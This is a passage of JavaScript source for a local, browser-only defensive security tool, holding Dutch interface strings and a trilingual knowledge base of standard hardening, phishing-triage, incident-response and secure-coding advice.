 scTitle:"Secrets-scanner & wachtwoordsterkte", scSub:"Plak code, configuratie of tekst om te scannen op blootgestelde secrets (API-sleutels, tokens, wachtwoorden). Resultaten worden deels gemaskeerd en verlaten je apparaat nooit.",
 scLabel:"Te scannen tekst", scPh:"Plak hier code of tekst…",
 scHow:"We zoeken naar bekende patronen: AWS-, GitHub-, Stripe-, Google- en Slack-sleutels, JWT's, privésleutels en hardcoded wachtwoorden. Elk geheim in code of logs moet als blootgesteld worden beschouwd en direct worden geroteerd.",
 scClean:"Geen indicatoren van bekende gevoelige-data-patronen gevonden in deze tekst. Let op: geen bevindingen garandeert niet dat er geen enkel geheim in zit.",
 pwTitle:"Wachtwoordsterkte controleren", pwLabel:"Wachtwoord (verlaat je browser nooit)", pwPh:"Typ een wachtwoord om het lokaal te controleren…",
 show:"Toon", hide:"Verberg", pwEntropy:"Geschatte entropie", pwBits:"bits",
 pwHow:"Entropie wordt geschat op basis van lengte en tekensetgrootte, met aftrek voor herhaalde/opeenvolgende patronen en veelvoorkomende woorden. 60+ bits is goed; 80+ bits is uitstekend voor een wachtwoordzin.",
 stTitle:"security.txt — valideren & genereren (RFC 9116)", stSub:"Valideer een bestaande security.txt, of genereer een nieuwe voor je site met live voorbeeld.",
 stValidate:"Validatiemodus", stGenerate:"Generatiemodus",
 stValLabel:"Inhoud van security.txt", stValPh:"Contact: mailto:security@example.com\nExpires: 2027-01-01T00:00:00.000Z\n…",
 stHow:"Volgens RFC 9116: Contact en Expires zijn verplicht, en Expires moet minder dan een jaar vooruit liggen. Optionele velden (Encryption, Preferred-Languages, Canonical, Policy, Acknowledgments) verhogen de score.",
 stContact:"Contact *", stExpires:"Expires *", stEncryption:"URL van encryptiesleutel", stLangs:"Preferred-Languages", stCanonical:"Canonieke URL", stPolicy:"URL van disclosure-beleid", stAck:"URL van Acknowledgments",
 stPreview:"Live voorbeeld", stCopyFile:"Kopieer bestand", stDownload:"Download security.txt",
 tkTitle:"Wachtwoordgenerator & hashing", tkSub:"Lokale crypto-tools: genereer sterke wachtwoorden met veilige willekeur en bereken SHA-hashes via WebCrypto.",
 genTitle:"Sterke-wachtwoordgenerator", genLen:"Lengte", genLower:"Kleine letters", genUpper:"Hoofdletters", genDigits:"Cijfers", genSymbols:"Symbolen", genBtn:"Genereer wachtwoord",
 hashTitle:"Hashgenerator", hashLabel:"Te hashen tekst", hashPh:"Typ of plak hier tekst…", hashBtn:"Bereken hashes",
 hashNote:"Hashes worden lokaal berekend via WebCrypto. Hashing is geen encryptie: sla wachtwoorden nooit op met plain SHA — gebruik Argon2id of bcrypt.",
 clTitle:"Interactieve hardening-checklist", clSub:"Vink af wat je hebt gedaan voor accounts, apparaten, netwerk en back-ups, en volg je voortgang. Er wordt niets bewaard buiten deze sessie.",
 clDone:"Gedaan", clOf:"van", clReset:"Checklist resetten",
 clMsg0:"Begin met de belangrijkste stap: MFA op je hoofde-mail.", clMsg50:"Goede voortgang — maak de rest af, vooral back-ups.", clMsg90:"Uitstekende hardening! Bekijk de lijst elke paar maanden.", clMsg100:"Basis-hardening compleet 🎉 Blijf updaten en controleer periodiek.",
 pbTitle:"Incidentrespons-playbook", pbSub:"Geordende, praktische stappen voor drie veelvoorkomende scenario's. Volg ze in volgorde en vink elke stap af.",
 pbReset:"Stappen resetten",
 gdTitle:"Beknopte defensieve gidsen", gdSub:"Een snelle referentie voor dagelijkse bescherming — tik op een gids om deze te openen.",
 abTitle:"Over CyberShield AI", abSub:"Volledig lokale defensieve tools, privacy by design.",
 abPrivacyT:"Privacy by design", abPrivacy:"Alle analyse draait in je browser. Geen servers, geen accounts, geen cookies, geen trackers, geen externe bibliotheken. Je kunt deze pagina opslaan en offline gebruiken. Wat je hier plakt — wachtwoorden, logs, secrets — verlaat je apparaat nooit.",
 abStdT:"Standaarden & referenties", abStd:"Het advies volgt gevestigde praktijk van OWASP, MITRE ATT&CK, NIST CSF 2.0, CIS Controls v8 en RFC 9116.",
 abAccT:"Toegankelijkheid", abAcc:"Drie talen (Arabisch met volledige RTL, Engels, Nederlands), toetsenbordnavigatie, tab-rollen voor schermlezers, hoog contrast en een skip-to-content-link.",
 abLicT:"Licentie & disclaimer", abLic:"Open source onder de MIT-licentie, door Aseel Al-Rusabi (Gouda, Nederland). Resultaten zijn educatief advies, geen vervanging voor een professionele security-audit. De assistent is een lokale regelgebaseerde kennisbank en geeft alleen defensief advies.",
 exportEmpty:"Voer eerst minstens één tool uit en exporteer daarna de resultaten.", exportDone:"Exportbestand gedownload ✓"
}};
function T(k){ return (I18N[LANG] && I18N[LANG][k]) || I18N.en[k] || k; }
function esc(s){ return String(s==null?"":s).replace(/[&<>"']/g,function(c){return {"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;","'":"&#39;"}[c];}); }
var RESULTS = {}; /* tool -> {score, severity, summary} for export */

/* ================= Assistant knowledge base ================= */
var KB = [
{id:"wifi", kw:["wifi","wi-fi","router","wpa","ssid","واي فاي","راوتر","شبكة منزلية","شبكتي","draadloos","thuisnetwerk"],
 ar:{t:"تحصين الواي فاي والراوتر المنزلي",b:["غيّر كلمة مرور مسؤول الراوتر الافتراضية إلى عبارة طويلة فريدة، وعطّل الإدارة عن بُعد (Remote Management).","استخدم WPA3 إن توفر، وإلا WPA2-AES فقط — وتجنّب WEP وTKIP تماماً.","عطّل WPS؛ فهو ثغرة معروفة لتخمين رمز PIN.","حدّث البرنامج الثابت (Firmware) للراوتر بانتظام وفعّل التحديث التلقائي إن وجد.","أنشئ شبكة ضيوف (Guest Network) منفصلة للزوار وأجهزة إنترنت الأشياء، مع عزل العملاء.","اختر اسم شبكة (SSID) لا يكشف اسمك أو عنوانك، واستخدم كلمة مرور واي فاي طويلة (16 حرفاً فأكثر).","راجع قائمة الأجهزة المتصلة شهرياً وافصل أي جهاز لا تعرفه."]},
 en:{t:"Home Wi-Fi & router hardening",b:["Change the default router admin password to a long, unique passphrase and disable remote management.","Use WPA3 if available, otherwise WPA2-AES only — never WEP or TKIP.","Turn WPS off; its PIN can be brute-forced.","Update router firmware regularly and enable auto-update if offered.","Create a separate guest network for visitors and IoT devices, with client isolation on.","Pick an SSID that does not reveal your name or address, and use a long Wi-Fi password (16+ characters).","Review the connected-devices list monthly and remove anything you do not recognize."]},
 nl:{t:"Wifi- & router-hardening thuis",b:["Wijzig het standaard admin-wachtwoord van de router in een lange, unieke wachtwoordzin en schakel beheer op afstand uit.","Gebruik WPA3 als dat kan, anders alleen WPA2-AES — nooit WEP of TKIP.","Zet WPS uit; de pincode is te kraken.","Update de routerfirmware regelmatig en schakel automatische updates in als dat kan.","Maak een apart gastnetwerk voor bezoekers en IoT-apparaten, met client-isolatie aan.","Kies een SSID die je naam of adres niet verraadt en gebruik een lang wifi-wachtwoord (16+ tekens).","Controleer maandelijks de lijst met verbonden apparaten en verwijder onbekende apparaten."]}},
{id:"mfa", kw:["mfa","2fa","password","passphrase","authenticator","كلمة المرور","كلمات المرور","المصادقة الثنائية","التحقق بخطوتين","wachtwoord","tweestapsverificatie","authenticatie"],
 ar:{t:"كلمات المرور والمصادقة الثنائية (MFA)",b:["استخدم عبارة مرور طويلة فريدة لكل حساب (16 حرفاً فأكثر) واحفظها في مدير كلمات مرور موثوق.","فعّل المصادقة الثنائية في كل مكان، وفضّل مفاتيح المرور (Passkeys) أو تطبيق مصادقة على رسائل SMS.","احفظ رموز الاسترداد في مكان آمن غير متصل بالإنترنت.","لا تعيد استخدام كلمة المرور نفسها أبداً؛ تسريب واحد يفتح كل حساباتك (Credential Stuffing).","راجع جلسات تسجيل الدخول والأجهزة المرتبطة بحساباتك المهمة كل بضعة أشهر.","جرّب مولّد كلمات المرور وفحص القوة في تبويبَي «الأسرار» و«مولّدات وتجزئة» هنا."]},
 en:{t:"Passwords & MFA",b:["Use a long, unique passphrase per account (16+ characters) stored in a reputable password manager.","Enable MFA everywhere; prefer passkeys or an authenticator app over SMS codes.","Store recovery codes somewhere safe and offline.","Never reuse passwords — one leak unlocks every account (credential stuffing).","Review active sessions and linked devices on important accounts every few months.","Try the password generator and strength check in the Secrets and Generator & Hash tabs here."]},
 nl:{t:"Wachtwoorden & MFA",b:["Gebruik per account een lange, unieke wachtwoordzin (16+ tekens) in een betrouwbare wachtwoordmanager.","Schakel MFA overal in; geef de voorkeur aan passkeys of een authenticator-app boven sms-codes.","Bewaar herstelcodes op een veilige, offline plek.","Hergebruik wachtwoorden nooit — één lek opent al je accounts (credential stuffing).","Controleer actieve sessies en gekoppelde apparaten van belangrijke accounts om de paar maanden.","Probeer de wachtwoordgenerator en sterktecontrole in de tabs Secrets en Generator & Hash hier."]}},
{id:"phishing", kw:["phishing","تصيّد","تصيد","رسالة مشبوهة","رابط مشبوه","احتيال","fraude","verdachte e-mail","verdachte link"],
 ar:{t:"فرز رسائل التصيّد",b:["تحقق من نطاق المرسل حرفاً بحرف؛ الانتحال يستخدم نطاقات مشابهة بصرياً أو Punycode.","مرّر المؤشر فوق الرابط (دون نقر) وقارن الوجهة الحقيقية بالنص الظاهر.","علامات خطر: استعجال وتهديد، طلب كلمة مرور أو رمز تحقق، مرفقات غير متوقعة، أخطاء لغوية.","لا تستخدم أرقام الهاتف أو الروابط داخل الرسالة؛ تواصل مع الجهة عبر موقعها الرسمي.","أبلغ عن الرسالة كتصيّد في بريدك ثم احذفها.","الصق النص أو الرابط في تبويب «التصيّد» هنا لتحليل فوري محلي."]},
 en:{t:"Phishing triage",b:["Check the sender domain character by character; spoofing uses lookalike or punycode domains.","Hover over links (without clicking) and compare the real destination with the visible text.","Red flags: urgency and threats, requests for passwords or codes, unexpected attachments, poor language.","Never use phone numbers or links from the message; contact the organization via its official site.","Report the message as phishing in your mail app, then delete it.","Paste the text or URL into the Phishing tab here for instant local analysis."]},
 nl:{t:"Phishing-triage",b:["Controleer het afzenderdomein teken voor teken; spoofing gebruikt lookalike- of punycode-domeinen.","Beweeg over links (zonder te klikken) en vergelijk de echte bestemming met de zichtbare tekst.","Rode vlaggen: urgentie en dreiging, verzoeken om wachtwoorden of codes, onverwachte bijlagen, slechte taal.","Gebruik nooit telefoonnummers of links uit het bericht; benader de organisatie via haar officiële site.","Meld het bericht als phishing in je mail-app en verwijder het.","Plak de tekst of URL in de tab Phishing hier voor directe lokale analyse."]}},
{id:"incident", kw:["incident","response","breach","حادث","استجابة","اختراق","تسريب","incidentrespons","datalek","inbraak"],
 ar:{t:"الاستجابة للحوادث — الخطوات الأساسية",b:["احتوِ أولاً: افصل الجهاز المصاب عن الشبكة (لا تطفئه إن أمكن للحفاظ على الأدلة).","غيّر كلمات المرور من جهاز نظيف آخر، وابدأ بالبريد الرئيسي ثم البنوك.","ألغِ الجلسات النشطة وفعّل المصادقة الثنائية في كل حساب مهم.","وثّق ما حدث: الوقت، الرسائل، الروابط، ولقطات الشاشة.","راقب حساباتك البنكية وبريدك لأسابيع، وفعّل تنبيهات تسجيل الدخول.","في العمل: أبلغ فريق الأمن فوراً؛ وفي الاتحاد الأوروبي قد يلزم الإبلاغ خلال 72 ساعة (GDPR).","افتح تبويب «خطة الاستجابة» هنا لخطوات تفاعلية حسب السيناريو."]},
 en:{t:"Incident response — core steps",b:["Contain first: disconnect the affected device from the network (avoid powering off, to preserve evidence).","Change passwords from a different, clean device — main email first, then banking.","Revoke active sessions and enable MFA on every important account.","Document what happened: times, messages, links, screenshots.","Monitor bank and email accounts for weeks and enable login alerts.","At work, notify the security team immediately; in the EU, GDPR may require reporting within 72 hours.","Open the Incident playbook tab here for interactive, scenario-based steps."]},
 nl:{t:"Incidentrespons — kernstappen",b:["Beperk eerst: koppel het getroffen apparaat los van het netwerk (zet het bij voorkeur niet uit, om bewijs te bewaren).","Wijzig wachtwoorden vanaf een ander, schoon apparaat — eerst hoofde-mail, dan bankzaken.","Trek actieve sessies in en schakel MFA in op elk belangrijk account.","Documenteer wat er gebeurde: tijden, berichten, links, screenshots.","Monitor bank- en e-mailaccounts wekenlang en schakel inlogmeldingen in.","Meld het op het werk direct bij het securityteam; in de EU kan de AVG melding binnen 72 uur vereisen.","Open de tab Incident-playbook hier voor interactieve stappen per scenario."]}},
{id:"hacked", kw:["hacked","compromised","تم اختراقي","اخترق حسابي","حسابي مخترق","gehackt","account overgenomen","ingebroken"],
 ar:{t:"ماذا تفعل إذا اختُرق حسابك؟",b:["من جهاز نظيف: غيّر كلمة المرور فوراً إلى عبارة طويلة فريدة.","فعّل المصادقة الثنائية وألغِ كل الجلسات والأجهزة الأخرى.","تحقق من قواعد تحويل البريد وعناوين الاسترداد؛ المهاجمون يغيّرونها للبقاء.","راجع نشاط الحساب: رسائل مرسلة، مشتريات، تغييرات إعدادات.","إذا تعذّر الدخول، استخدم استرداد الحساب الرسمي لدى المزوّد فقط.","أخبر جهات اتصالك إن أُرسلت رسائل احتيالية باسمك، وراقب حساباتك المالية."]},
 en:{t:"What to do if your account is hacked",b:["From a clean device, change the password immediately to a long, unique passphrase.","Enable MFA and revoke all other sessions and devices.","Check mail-forwarding rules and recovery addresses — attackers change them to persist.","Review account activity: sent mail, purchases, settings changes.","If you are locked out, use only the provider's official account recovery.","Warn your contacts if scam messages were sent in your name, and watch your finances."]},
 nl:{t:"Wat te doen als je account is gehackt",b:["Wijzig vanaf een schoon apparaat direct het wachtwoord in een lange, unieke wachtwoordzin.","Schakel MFA in en trek alle andere sessies en apparaten in.","Controleer doorstuurregels en hersteladressen — aanvallers wijzigen die om toegang te houden.","Controleer accountactiviteit: verzonden mail, aankopen, instellingswijzigingen.","Ben je buitengesloten, gebruik dan alleen het officiële accountherstel van de provider.","Waarschuw je contacten als er scam-berichten in jouw naam zijn verstuurd en houd je financiën in de gaten."]}},
{id:"backup", kw:["backup","ransomware","نسخ احتياطي","نسخة احتياطية","فدية","برمجيات الفدية","back-up","ransomware","gijzelsoftware"],
 ar:{t:"النسخ الاحتياطي والدفاع ضد برمجيات الفدية",b:["طبّق قاعدة 3-2-1: ثلاث نسخ، على وسيطين مختلفين، وواحدة خارج الموقع أو غير متصلة.","اجعل نسخة واحدة على الأقل غير قابلة للتعديل (Immutable) أو مفصولة عن الشبكة؛ الفدية تشفّر النسخ المتصلة أيضاً.","اختبر الاستعادة فعلياً كل بضعة أشهر؛ نسخة لم تُختبر ليست نسخة.","حدّث نظامك وبرامجك، وعطّل وحدات الماكرو في ملفات Office من مصادر مجهولة.","طبّق أقل صلاحيات ممكنة: حساب يومي عادي لا مسؤول.","إن أصابتك فدية: افصل الشبكة فوراً، لا تدفع، وأبلغ الشرطة وفريق الأمن."]},
 en:{t:"Backups & ransomware defense",b:["Follow 3-2-1: three copies, on two different media, one off-site or offline.","Keep at least one copy immutable or disconnected — ransomware encrypts attached backups too.","Test restores every few months; an untested backup is not a backup.","Patch your OS and apps, and disable Office macros from unknown sources.","Use least privilege: a standard daily account, not admin.","If hit by ransomware: disconnect from the network at once, do not pay, and report to police/security."]},
 nl:{t:"Back-ups & ransomware-verdediging",b:["Volg 3-2-1: drie kopieën, op twee verschillende media, één off-site of offline.","Houd minstens één kopie immutable of losgekoppeld — ransomware versleutelt ook aangesloten back-ups.","Test herstel om de paar maanden; een ongeteste back-up is geen back-up.","Patch je OS en apps en schakel Office-macro's van onbekende bronnen uit.","Gebruik least privilege: een standaard dagelijks account, geen admin.","Getroffen door ransomware: koppel direct los van het netwerk, betaal niet en meld het bij politie/security."]}},
{id:"social", kw:["social engineering","هندسة اجتماعية","احتيال هاتفي","مكالمة احتيالية","social engineering","telefonische fraude","oplichting"],
 ar:{t:"الدفاع ضد الهندسة الاجتماعية",b:["البنوك والجهات الرسمية لا تطلب كلمة المرور أو رمز التحقق أبداً — لا بالهاتف ولا بالبريد.","أوقف أي مكالمة ضاغطة، ثم اتصل أنت بالرقم الرسمي على البطاقة أو الموقع.","تحقق من طلبات تحويل المال أو تغيير الحساب عبر قناة ثانية مستقلة.","احذر انتحال الصوت بالذكاء الاصطناعي: اتفق مع عائلتك على كلمة سر عائلية للطوارئ.","قلّل ما تنشره علناً عن عملك وسفرك وعائلتك؛ يُستخدم لبناء قصص مقنعة."]},
 en:{t:"Defending against social engineering",b:["Banks and officials never ask for your password or verification code — not by phone, not by email.","Hang up on pressuring calls, then call back yourself using the official number on your card or the website.","Verify money-transfer or account-change requests through a second, independent channel.","Beware AI voice cloning: agree a family code word for emergencies.","Share less publicly about work, travel, and family; it is used to build convincing stories."]},
 nl:{t:"Verdediging tegen social engineering",b:["Banken en instanties vragen nooit om je wachtwoord of verificatiecode — niet telefonisch, niet per e-mail.","Hang op bij drukkende gesprekken en bel zelf terug via het officiële nummer op je pas of de website.","Verifieer verzoeken om geld over te maken of accounts te wijzigen via een tweede, onafhankelijk kanaal.","Pas op voor AI-stemklonen: spreek een familiecodewoord af voor noodgevallen.","Deel minder publiek over werk, reizen en familie; dat wordt gebruikt voor overtuigende verhalen."]}},
{id:"browser", kw:["browser","privacy","متصفح","خصوصية","تتبع","browser","privacy","tracking","cookies"],
 ar:{t:"تحصين المتصفح والخصوصية",b:["حدّث المتصفح تلقائياً؛ معظم الاختراقات تستغل ثغرات قديمة معروفة.","فعّل الحماية المعززة من التتبع وحظر ملفات تعريف ارتباط الطرف الثالث.","قلّل الإضافات إلى الضروري فقط ومن مصادر رسمية، وراجع صلاحياتها.","استخدم HTTPS دائماً (وضع HTTPS-Only) وتحقق من القفل قبل إدخال بيانات حساسة.","افصل التصفح: ملف متصفح للبنوك والعمل، وآخر للتصفح العام.","راجع صلاحيات المواقع (كاميرا، موقع، إشعارات) واحذف ما لا تحتاجه."]},
 en:{t:"Browser & privacy hardening",b:["Auto-update your browser; most exploitation targets known, patched flaws.","Enable enhanced tracking protection and block third-party cookies.","Keep extensions to the essential few from official stores, and review their permissions.","Use HTTPS everywhere (HTTPS-Only mode) and check the padlock before entering sensitive data.","Separate browsing: one browser profile for banking/work, another for general web.","Review site permissions (camera, location, notifications) and remove what you do not need."]},
 nl:{t:"Browser- & privacy-hardening",b:["Update je browser automatisch; de meeste aanvallen misbruiken bekende, gepatchte lekken.","Schakel versterkte trackingbescherming in en blokkeer cookies van derden.","Beperk extensies tot het essentiële, uit officiële stores, en controleer hun machtigingen.","Gebruik overal HTTPS (HTTPS-Only-modus) en controleer het slotje voordat je gevoelige gegevens invoert.","Scheid je browsen: één browserprofiel voor bank/werk, een ander voor algemeen web.","Controleer sitemachtigingen (camera, locatie, meldingen) en verwijder wat je niet nodig hebt."]}},
{id:"updates", kw:["update","patch","تحديث","تحديثات","ثغرة","updates","patchen","bijwerken"],
 ar:{t:"التحديثات والتصحيحات",b:["فعّل التحديث التلقائي لنظام التشغيل والمتصفح والتطبيقات.","أعد تشغيل الجهاز بعد التحديثات الأمنية؛ كثير منها لا يكتمل قبل إعادة التشغيل.","احذف البرامج التي انتهى دعمها أو استبدلها — لا تصلها تصحيحات أبداً.","حدّث أيضاً الراوتر والطابعة وأجهزة المنزل الذكي، لا الحاسوب فقط.","نزّل التحديثات من المصدر الرسمي فقط، لا من نوافذ منبثقة."]},
 en:{t:"Updates & patching",b:["Enable automatic updates for your OS, browser, and apps.","Restart after security updates; many only finish applying on reboot.","Remove or replace end-of-life software — it never receives patches.","Update the router, printer, and smart-home devices too, not just the computer.","Get updates only from the official source, never from pop-ups."]},
 nl:{t:"Updates & patchen",b:["Schakel automatische updates in voor je OS, browser en apps.","Herstart na beveiligingsupdates; veel worden pas bij herstart volledig toegepast.","Verwijder of vervang end-of-life software — die krijgt nooit patches.","Update ook router, printer en smart-home-apparaten, niet alleen de computer.","Haal updates alleen van de officiële bron, nooit uit pop-ups."]}},
{id:"securecoding", kw:["secure coding","owasp","xss","sql injection","برمجة آمنة","ثغرات الويب","veilig programmeren","kwetsbaarheden"],
 ar:{t:"أساسيات البرمجة الآمنة (OWASP)",b:["تحقق من كل مدخلات المستخدم في الخادم، واعتبرها غير موثوقة دائماً.","استخدم الاستعلامات المُعامَلة (Parameterized Queries) لمنع حقن SQL.","رمّز المخرجات لمنع XSS، وطبّق سياسة CSP صارمة.","خزّن كلمات المرور بـ Argon2id أو bcrypt مع ملح، لا بـ SHA وحده.","لا تضع أسراراً في الكود؛ استخدم متغيرات بيئة ومدير أسرار، ودوّر أي سر تسرّب.","فعّل ترويسات الأمان (CSP وHSTS وغيرها) — افحصها في تبويب «الترويسات» هنا.","حدّث المكتبات والتبعيات وراقب تنبيهات الثغرات فيها."]},
 en:{t:"Secure coding basics (OWASP)",b:["Validate all user input on the server; always treat it as untrusted.","Use parameterized queries to prevent SQL injection.","Encode output to prevent XSS and enforce a strict CSP.","Hash passwords with Argon2id or bcrypt plus salt — never plain SHA.","Keep secrets out of code; use environment variables and a secrets manager, and rotate anything leaked.","Enable security headers (CSP, HSTS, …) — check them in the Headers tab here.","Keep libraries and dependencies updated and watch their vulnerability alerts."]},
 nl:{t:"Basis van veilig programmeren (OWASP)",b:["Valideer alle gebruikersinvoer op de server; beschouw deze altijd als onbetrouwbaar.","Gebruik geparametriseerde queries om SQL-injectie te voorkomen.","Encodeer output om XSS te voorkomen en handhaaf een strikte CSP.","Hash wachtwoorden met Argon2id of bcrypt plus salt — nooit plain SHA.","Houd secrets uit code; gebruik omgevingsvariabelen en een secrets manager, en roteer alles wat lekt.","Schakel security-headers in (CSP, HSTS, …) — controleer ze in de tab Headers hier.","Houd bibliotheken en dependencies up-to-date en volg hun kwetsbaarheidsmeldingen."]}},
{id:"linux", kw:["linux","ssh","لينكس","خادم لينكس"],
 ar:{t:"قائمة تحصين لينكس",b:["حدّث الحزم بانتظام وفعّل التحديثات الأمنية التلقائية.","عطّل دخول root عبر SSH واستخدم مفاتيح بدل كلمات المرور، مع Fail2ban.","فعّل جداراً نارياً (ufw/nftables) واسمح فقط بالمنافذ اللازمة.","طبّق أقل صلاحيات: حسابات خدمة منفصلة وsudo محدود.","فعّل SELinux أو AppArmor وراجع السجلات دورياً.","انسخ الإعدادات والبيانات احتياطياً خارج الخادم واختبر الاستعادة."]},
 en:{t:"Linux hardening checklist",b:["Patch packages regularly and enable automatic security updates.","Disable root SSH login, use keys instead of passwords, and add Fail2ban.","Enable a firewall (ufw/nftables) and allow only required ports.","Apply least privilege: separate service accounts and limited sudo.","Enable SELinux or AppArmor and review logs regularly.","Back up config and data off-server and test restores."]},
 nl:{t:"Linux-hardening-checklist",b:["Patch pakketten regelmatig en schakel automatische security-updates in.","Schakel root-SSH-login uit, gebruik sleutels in plaats van wachtwoorden en voeg Fail2ban toe.","Schakel een firewall in (ufw/nftables) en sta alleen vereiste poorten toe.","Pas least privilege toe: aparte serviceaccounts en beperkte sudo.","Schakel SELinux of AppArmor in en controleer logs regelmatig.","Back-up configuratie en data buiten de server en test herstel."]}},
{id:"windows", kw:["windows","ويندوز","مايكروسوفت"],
 ar:{t:"تحصين ويندوز",b:["فعّل Windows Update التلقائي وMicrosoft Defender مع الحماية من العبث.","فعّل BitLocker لتشفير القرص وحساباً عادياً للاستخدام اليومي.","عطّل وحدات ماكرو Office من الإنترنت وفعّل قواعد تقليل سطح الهجوم (ASR).","استخدم Windows Hello أو مفاتيح مرور بدل كلمة مرور وحدها.","راجع البرامج المثبتة وبرامج بدء التشغيل واحذف غير اللازم."]},
 en:{t:"Windows hardening",b:["Enable automatic Windows Update and Microsoft Defender with tamper protection.","Turn on BitLocker disk encryption and use a standard account daily.","Block Office macros from the internet and enable Attack Surface Reduction (ASR) rules.","Use Windows Hello or passkeys instead of a password alone.","Review installed apps and startup programs; remove what you do not need."]},
 nl:{t:"Windows-hardening",b:["Schakel automatische Windows Update in en Microsoft Defender met tamper protection.","Zet BitLocker-schijfversleuteling aan en gebruik dagelijks een standaardaccount.","Blokkeer Office-macro's van internet en schakel Attack Surface Reduction (ASR)-regels in.","Gebruik Windows Hello of passkeys in plaats van alleen een wachtwoord.","Controleer geïnstalleerde apps en opstartprogramma's; verwijder wat je niet nodig hebt."]}},
{id:"headers", kw:["header","csp","hsts","nginx","ترويسات","ترويسة","headers","beveiligingsheaders"],
 ar:{t:"ترويسات أمان HTTP",b:["Content-Security-Policy: حدّد مصادر المحتوى المسموحة وقلّل خطر XSS.","Strict-Transport-Security (HSTS): أجبر المتصفح على HTTPS دائماً.","X-Content-Type-Options: nosniff لمنع تخمين نوع المحتوى.","X-Frame-Options أو frame-ancestors لمنع التضمين الخبيث (Clickjacking).","Referrer-Policy وPermissions-Policy لتقليل تسريب البيانات وصلاحيات المتصفح.","الصق ترويسات موقعك في تبويب «الترويسات» هنا للحصول على تقدير ومقتطفات إصلاح لـ Nginx وApache وExpress."]},
 en:{t:"HTTP security headers",b:["Content-Security-Policy: restrict allowed content sources and reduce XSS risk.","Strict-Transport-Security (HSTS): force browsers to always use HTTPS.","X-Content-Type-Options: nosniff stops MIME-type sniffing.","X-Frame-Options or frame-ancestors prevents malicious framing (clickjacking).","Referrer-Policy and Permissions-Policy limit data leakage and browser features.","Paste your site's headers in the Headers tab here for a grade and fix snippets for Nginx, Apache, and Express."]},
 nl:{t:"HTTP-security-headers",b:["Content-Security-Policy: beperk toegestane contentbronnen en verminder XSS-risico.","Strict-Transport-Security (HSTS): dwing browsers altijd HTTPS te gebruiken.","X-Content-Type-Options: nosniff stopt MIME-type-sniffing.","X-Frame-Options of frame-ancestors voorkomt kwaadaardige framing (clickjacking).","Referrer-Policy en Permissions-Policy beperken datalekken en browserfuncties.","Plak de headers van je site in de tab Headers hier voor een cijfer en fix-snippets voor Nginx, Apache en Express."]}},
{id:"emailauth", kw:["spf","dkim","dmarc","بريد إلكتروني","مصادقة البريد","e-mailauthenticatie","mailbeveiliging"],
 ar:{t:"مصادقة البريد: SPF وDKIM وDMARC",b:["SPF: يحدد الخوادم المسموح لها بالإرسال باسم نطاقك.","DKIM: توقيع تشفيري يثبت أن الرسالة لم تُعدَّل.","DMARC: سياسة تخبر المستقبِلين ماذا يفعلون عند فشل SPF/DKIM، مع تقارير.","ابدأ بـ DMARC بوضع p=none للمراقبة، ثم انتقل إلى quarantine ثم reject.","افحص ترويسات رسالة في تبويب «البريد» هنا لكشف الانتحال."]},
 en:{t:"Email authentication: SPF, DKIM & DMARC",b:["SPF lists which servers may send mail for your domain.","DKIM adds a cryptographic signature proving the message was not altered.","DMARC tells receivers what to do when SPF/DKIM fail, with reporting.","Start DMARC at p=none to monitor, then move to quarantine, then reject.","Check a message's headers in the Email tab here to spot spoofing."]},
 nl:{t:"E-mailauthenticatie: SPF, DKIM & DMARC",b:["SPF vermeldt welke servers mail mogen versturen voor je domein.","DKIM voegt een cryptografische handtekening toe die bewijst dat het bericht niet is gewijzigd.","DMARC vertelt ontvangers wat te doen als SPF/DKIM falen, met rapportage.","Begin DMARC met p=none om te monitoren, ga dan naar quarantine en daarna reject.","Controleer headers van een bericht in de tab E-mail hier om spoofing te herkennen."]}},
{id:"frameworks", kw:["mitre","nist","cis","framework","أطر","معايير","kader","standaarden"],
 ar:{t:"أطر العمل المرجعية",b:["MITRE ATT&CK: خريطة تكتيكات وتقنيات المهاجمين (مثل T1110 التخمين، T1566 التصيّد) لبناء الكشف والدفاع.","NIST CSF 2.0: ست وظائف — الحوكمة، التحديد، الحماية، الكشف، الاستجابة، التعافي.","CIS Controls v8: 18 ضابطاً عملياً مرتباً بالأولوية، من جرد الأصول إلى الاستجابة للحوادث.","OWASP Top 10: أخطر ثغرات تطبيقات الويب وأساس البرمجة الآمنة.","ابدأ بضوابط CIS الأساسية (IG1) إن كنت فرداً أو فريقاً صغيراً."]},
 en:{t:"Reference frameworks",b:["MITRE ATT&CK: a map of attacker tactics and techniques (e.g. T1110 brute force, T1566 phishing) for building detection and defense.","NIST CSF 2.0: six functions — Govern, Identify, Protect, Detect, Respond, Recover.","CIS Controls v8: 18 prioritized, practical controls from asset inventory to incident response.","OWASP Top 10: the most critical web application risks and the basis of secure coding.","Start with the CIS basic safeguards (IG1) if you are an individual or small team."]},
 nl:{t:"Referentiekaders",b:["MITRE ATT&CK: een kaart van aanvalstactieken en -technieken (bijv. T1110 brute force, T1566 phishing) om detectie en verdediging op te bouwen.","NIST CSF 2.0: zes functies — Govern, Identify, Protect, Detect, Respond, Recover.","CIS Controls v8: 18 geprioriteerde, praktische controls van asset-inventaris tot incidentrespons.","OWASP Top 10: de meest kritieke webapplicatierisico's en de basis van veilig programmeren.","Begin met de CIS-basismaatregelen (IG1) als je een individu of klein team bent."]}},
{id:"sectxt", kw:["security.txt","rfc 9116","إفصاح","ثغرة في موقعي","kwetsbaarheid melden","disclosure"],
 ar:{t:"ملف security.txt (RFC 9116)",b:["ملف نصي في ‎/.well-known/security.txt‎ يخبر الباحثين كيف يبلغون عن الثغرات بأمان.","الحقلان الإلزاميان: Contact وExpires (أقل من سنة).","أضف Encryption وPreferred-Languages وPolicy لرفع الثقة.","أنشئ ملفك أو تحقق منه في تبويب security.txt هنا."]},
 en:{t:"security.txt (RFC 9116)",b:["A text file at /.well-known/security.txt telling researchers how to report vulnerabilities safely.","Required fields: Contact and Expires (less than one year ahead).","Add Encryption, Preferred-Languages, and Policy to build trust.","Generate or validate yours in the security.txt tab here."]},
 nl:{t:"security.txt (RFC 9116)",b:["Een tekstbestand op /.well-known/security.txt dat onderzoekers vertelt hoe ze kwetsbaarheden veilig melden.","Verplichte velden: Contact en Expires (minder dan een jaar vooruit).","Voeg Encryption, Preferred-Languages en Policy toe voor meer vertrouwen.","Genereer of valideer de jouwe in de tab security.txt hier."]}}
];
var CHIPS = {
 ar:["كيف أؤمّن الواي فاي والراوتر؟","المصادقة الثنائية وكلمات المرور","فرز رسالة تصيّد","ماذا أفعل إذا اختُرق حسابي؟","النسخ الاحتياطي 3-2-1","البرمجة الآمنة وOWASP","تحصين لينكس","ترويسات أمان HTTP"],
